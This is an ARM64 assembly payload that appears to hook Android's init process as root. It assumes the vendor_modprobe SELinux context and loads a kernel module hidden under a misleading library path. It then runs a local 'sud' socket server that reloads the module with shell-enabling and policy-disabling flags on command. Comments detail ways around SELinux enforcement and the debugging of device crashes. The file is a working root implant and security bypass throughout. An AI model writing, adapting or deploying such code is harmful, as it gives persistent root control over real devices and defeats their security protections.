    .arch armv8-a

    .include "include.inc"

    .global libcxx_start
    .global libcxx_data
    .global libcxx_len
    .global libcxx_first_inst_copy
    .data


libcxx_data:

mutex_file:
    .asciz "/dev/df"
exe_path:
    .asciz "/vendor/bin/insmod"
selinux_ctx:
    .asciz "u:r:vendor_modprobe:s0"
selinux_ctx_end:
attr_exec:
    .asciz "/proc/self/attr/exec"
mk_r0:
    .asciz "/dev/dfr0"
mk_r1:
    .asciz "/dev/dfr1"
mk_m0:
    .asciz "/dev/dfm0"
mk_rooted:
    .asciz "/dev/dfROOTED"
sh_path:
    .asciz "/system/bin/sh"
mk_ws:
    .asciz "/dev/dfws"
dash_c:
    .asciz "-c"
p_nokprobe:
    .asciz "nokprobe=1"
p_allow_shell:
    .asciz "allow_shell=1"
p_nopolicy:
    .asciz "nopolicy=1"
ko_target:
    .ascii "/vendor/lib64/libbinderdebug.so\0"
ko_target_end:
    .skip 9, 0                              /* capacity 40B: fits 39-char flacdec path + NUL */

    .balign 4
    .global libcxx_ko_target_off
libcxx_ko_target_off:
    .int ko_target - libcxx_data

    .align 4

libcxx_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!
    stp x19, x20, [sp, #-16]!   // o1s v50: shell uses x19 (trace fd);
                                // x19-x28 are callee-saved (init's own!).

    // Detect root uid = 0
    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, return

    // Detect init tid = 1
    // We need thread 1 to use the default namespace
    mov     x8, SYS_gettid
    svc     0
    cmp     w0, 1
    bne     return

    // To avoid later call of hook to execute payload, create file as mutex.
    // Mutex: openat(AT_FDCWD, "/dev/df", O_CREAT|O_EXCL|O_CLOEXEC, 0)
    // NOTE (o1s lesson, 2026-10-01): do NOT unlink stale markers here.
    // /dev is devtmpfs (wiped every boot), so a present /dev/df always
    // means THIS boot already fired. Unlinking re-arms the hook on every
    // init log call -> insmod storm -> module-load deadlock -> hardlockup
    // (lastkmsg #127: 5 concurrent insmods, TASK STUCK init).
    mov     x0, -100
    adr     x1, mutex_file
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0

    // return if fail to open (file exist)
    tbnz    w0, #31, return

    sub     sp, sp, 16

    // syscall(SYS_gettid);
    mov     x8, SYS_gettid
    svc     0
    str     w0, [sp, 8]

    // clone(CLONE_CHILD_SETTID   |
    //       CLONE_CHILD_CLEARTID |
    //       SIGCHLD, 0, NULL, NULL, &ctid)
    // NOTE: NO CLONE_VM here (although tempting for ENOMEM): worker runs
    // seconds while init resumes immediately; shared stack would corrupt
    // both. Full fork copies init mm (costly but safe); vfork-style is
    // only safe for immediately-exec'ing children (sud_child pattern).
    // Birth retry (o1s v62): clone fails fast (ENOMEM) under pressure;
    // spin briefly (transient dips pass in microseconds). On giveup,
    // UNLINK the mutex (next init log refires fresh — harmless, no
    // worker/insmod was ever born, so no #127 storm possible).
    mov     w9, #200
hk_retry:
    mov     x8, SYS_clone
    add     x4, sp, 8           // ctid
    mov     x3, xzr              // newtls
    mov     x2, xzr              // ptid
    mov     x1, xzr              // stack
    movl    x0, (CLONE_CHILD_SETTID | CLONE_CHILD_CLEARTID | SIGCHLD)
    svc     0
    cmp     w0, #0
    bge     hk_ok
    sub     w9, w9, #1
    cbnz    w9, hk_retry
    mov     x0, -100            // give up: unlink mutex for a later refire
    adr     x1, mutex_file
    mov     x2, xzr
    mov     x8, #35             // SYS_unlinkat
    svc     0
    b       return
hk_ok:
    str     w0, [sp, 8]         // save id
    add     sp, sp, 16

    cbnz    w0, return          // parent returns to init

    // ── worker child ──────────────────────────────────────────────────────
    // frame: [0..24] argv/status, [28] logfd, [32..56] sockaddr, [64..] logm
    sub     sp, sp, 192
    // grandchild (ko via vendor insmod, PROVEN vehicle): attr-write to
    // vendor_modprobe (load-bearing domain!), argv [insmod, ko_target],
    // clone+wait, dfr0/dfr1 markers, then server below (ko-first!).
    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr             // ctid (valid ptr required w/ SETTID)
    mov     x8, #SYS_clone
    svc     0
    str     w0, [sp, 24]
    cbz     w0, grandchild
    str     x0, [sp, 16]
    add     x1, sp, 20
    mov     x2, xzr
    mov     x3, xzr
    mov     x8, #SYS_wait4
    svc     0
    ldr     w1, [sp, 20]
    lsr     w1, w1, #8
    and     w1, w1, #0xff
    cbnz    w1, g_rcnz
    adr     x1, mk_r0
    b       g_mkrc
g_rcnz:
    adr     x1, mk_r1
g_mkrc:
    mov     x0, -100
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0
    ldr     w1, [sp, 20]          // raw status: 0 <=> exit 0
    cbnz    w1, worker_cleanup    // ko failed: nothing downstream works
    // v82 dispatch server: EMPTY command = zero-fork probe (worker
    // creates dfROOTED itself, no fork/exec); otherwise fork + exec
    // sh -c <buf> (echo/touch ladder) with raw wait status into dfws.
    mov     x0, xzr               // umask(0): exact modes below
    mov     x8, #166
    svc     0
    mov     x0, #1                // AF_UNIX
    movl    x1, (1|0x80000)      // SOCK_STREAM|SOCK_CLOEXEC
    mov     x2, xzr
    mov     x8, #SYS_socket
    svc     0
    cmp     w0, #0
    blt     worker_cleanup
    mov     x19, x0               // srv fd
    mov     w9, #1
    strh    w9, [sp, 64]          // sun_family = AF_UNIX
    // run-27: ABSTRACT-namespace sud socket. No filesystem node is
    // created -> unix_mknod()/the SELinux mknod check never runs ->
    // bind succeeds while enforcing. Layout: [66]=0 abstract flag,
    // [67..69]="sud", [70]=trailing NUL (Android cutils convention).
    strb    wzr, [sp, 66]
    mov     w9, #0x7573           // "su" little-endian (0x73,0x75)
    strh    w9, [sp, 67]
    mov     w9, #0x64             // "d"
    strb    w9, [sp, 69]
    strb    wzr, [sp, 70]
    // (run-32: old run-26 µs-sequenced selinuxfs enforce write removed —
    // dead weight: binds fail via abstract route now; bytes needed for the
    // shell exec-context fix below).
    mov     x0, x19
    add     x1, sp, #64
    mov     x2, #6                // abstract name len: 2 family + 1 flag + 3 chars
                                  // NO trailing NUL: cutils/Java convention (AOSP
                                  // socket_local_client_connect uses offsetof+1+strlen);
                                  // kernel abstract match is length-exact (run-29 fix:
                                  // len 7 made "@sud@" -> connect ECONNREFUSED).
    mov     x8, #SYS_bind
    svc     0
    cmp     w0, #0
    blt     g_binde
    mov     x0, x19
    mov     x1, #4
    mov     x8, #SYS_listen
    svc     0
    cmp     w0, #0
    blt     worker_cleanup
    mov     x0, -100            // marker dfm0 (SERVING now)
    adr     x1, mk_m0
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0
sv_accept:
    mov     x0, x19
    mov     x1, xzr
    mov     x2, xzr
    mov     x8, #SYS_accept
    svc     0
    cmp     w0, #0
    blt     sv_accept
    str     x0, [sp, 24]        // client fd
    // Read command (<=96B) into [sp, 80] (frame 192: 80+96=176 fits).
    // shutdownOutput) = zero-fork probe: worker itself creates dfROOTED
    // (NO fork/exec). Non-empty = ladder: fork + exec sh -c <buf>.
    ldr     x0, [sp, 24]
    add     x1, sp, #80
    mov     x2, #96
    mov     x8, #SYS_read
    svc     0
    cmp     w0, #1
    blt     sv_zero
    add     x9, sp, #80
    strb    wzr, [x9, w0, sxtw]  // NUL-terminate at count
sv_fork:
    // run-31: PLAIN fork per client (SIGCHLD only). The vfork variant
    // (CLONE_VM|CLONE_VFORK) DEADLOCKED on GXDH: the child was found
    // sleeping in execve forever (rink-observed 2026-10-18: pid sat in
    // S with init argv, never exec'd), which suspended the worker and
    // queued every later command unaccepted. The grandchild insmod
    // path already uses plain clone and works; match it.
    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #SYS_clone
    svc     0
    cbz     w0, sv_child
    blt     sv_clonefail
    // parent: close client, wait ANY child (sequential loop: at most one
    // live child; grandchild long reaped), record raw status into dfws.
    ldr     x0, [sp, 24]
    mov     x8, #SYS_close
    svc     0
    movn    x0, #0              // wait4(-1): any child
    add     x1, sp, 20
    mov     x2, xzr
    mov     x3, xzr
    mov     x8, #SYS_wait4
    svc     0
    b       sv_wstat
sv_clonefail:
    str     w0, [sp, 20]        // -errno as status (clone itself died)
sv_wstat:
    mov     x0, -100
    adr     x1, mk_ws
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0444           // world-readable: app must READ status
    mov     x8, #SYS_openat
    svc     0
    add     x1, sp, #20         // x0 still = ws fd
    mov     x2, #4
    mov     x8, #SYS_write
    svc     0
    b       sv_accept
sv_zero:
    // zero-fork probe: connection with no command data (probe connects,
    // shutdowns output, sends nothing) -> create /dev/dfROOTED so the
    // app can confirm the full round-trip (restored run-29; cave had
    // slack for it after the abstract-len fix).
    mov     x0, -100
    adr     x1, mk_rooted
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0
sv_close:
    ldr     x0, [sp, 24]
    mov     x8, #SYS_close
    svc     0
    b       sv_accept
sv_child:
    // run-40: 'K' -> kv_child: insmod the KKO carrier with the upstream
    // flag set (nokprobe=1 first: the no-params load crashed the device
    // 2026-10-18 02:38, silent reset — kprobes are the prime suspect).
    // Anything else: exit 127 (the old auto-transition shell route is
    // powerless on this ROM; dfws still records the failure).
    ldrb    w9, [sp, #80]
    cmp     w9, #0x4B           // 'K'
    b.eq    kv_child
    mov     x0, #127
    mov     x8, #94
    svc     0
kv_child:
    // attr/exec = vendor_modprobe (same as grandchild), then
    // /vendor/bin/insmod <ko_target> nokprobe=1 allow_shell=1 nopolicy=1
    // NOTE (GXDH): nopolicy=1 is REQUIRED. Dropping it makes the KKO
    // publish its SELinux policy at init and the device hard-resets
    // (verified 2026-10-18 05:10; same class of failure as text/rodata
    //  patches under RKP).
    mov     x0, -100
    adr     x1, attr_exec
    movl    x2, (O_WRONLY|O_CLOEXEC)
    mov     x8, #SYS_openat
    svc     0
    adr     x1, selinux_ctx
    mov     x2, selinux_ctx_end - selinux_ctx
    mov     x8, #SYS_write
    svc     0
    adr     x0, exe_path
    str     x0, [sp, 0]
    adr     x0, ko_target
    str     x0, [sp, 8]
    adr     x0, p_nokprobe
    str     x0, [sp, 16]
    adr     x0, p_allow_shell
    str     x0, [sp, 24]
    adr     x0, p_nopolicy
    str     x0, [sp, 32]
    str     xzr, [sp, 40]
    mov     x1, sp
    adr     x0, exe_path
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0
    mov     x0, #127
    mov     x8, #94
    svc     0
worker_cleanup:
    // NOTE (o1s lesson, 2026-10-01, second edition): do NOT unlink the
    // mutex here. One shot per boot is the correct semantic (/dev is
    // devtmpfs: clean every boot; same-boot reruns need a reboot anyway).
    // Unlink-on-completion re-arms the hook on every init log call and
    // causes an insmod storm -> module-load deadlock -> hardlockup (#127).
    b       myexit

    // ── logm: log NUL-terminated msg at x0 to logd (tag DFRC). ──
    // Own frame (144B); worker slots reachable at sp+144. Clobbers x0-x7.
    // Reached ONLY via bl (never falls through from worker).
grandchild:
    mov     x0, -100
    adr     x1, attr_exec
    movl    x2, (O_WRONLY|O_CLOEXEC)
    mov     x8, #SYS_openat
    svc     0
    adr     x1, selinux_ctx
    mov     x2, selinux_ctx_end - selinux_ctx
    mov     x8, #SYS_write
    svc     0
    // NOTE: close(1)/close(2) was tried here and REVERTED (2026-10-17):
    // explicit console-fd close/flush may itself hit the dead PL011 UART
    // and stall the CPU (run 12 died ~1-2s after mutex with the closes in
    // place; runs 5-8 without them survived). Failure-path console output
    // is instead avoided by loading only always-success modules.
    adr     x1, exe_path
    str     x1, [sp]
    adr     x1, ko_target
    str     x1, [sp, 8]
    str     xzr, [sp, 16]
    adr     x0, exe_path
    mov     x1, sp
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0
    mov     x0, #1
    mov     x8, #SYS_exit
    svc     0
g_binde:
    // bind failed: straight to cleanup (run-34: dfE marker dropped for
    // space; the abstract bind is proven to work).
    b       worker_cleanup
myexit:
    mov     x0, #1
    mov     x8, #SYS_exit
    svc     0

return:
    ldp x19, x20, [sp], #16
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
libcxx_first_inst_copy:
    stp     x29, x30, [sp, #-32]!
    b       end
end:

libcxx_end:
libcxx_len:
    .word libcxx_end - libcxx_data
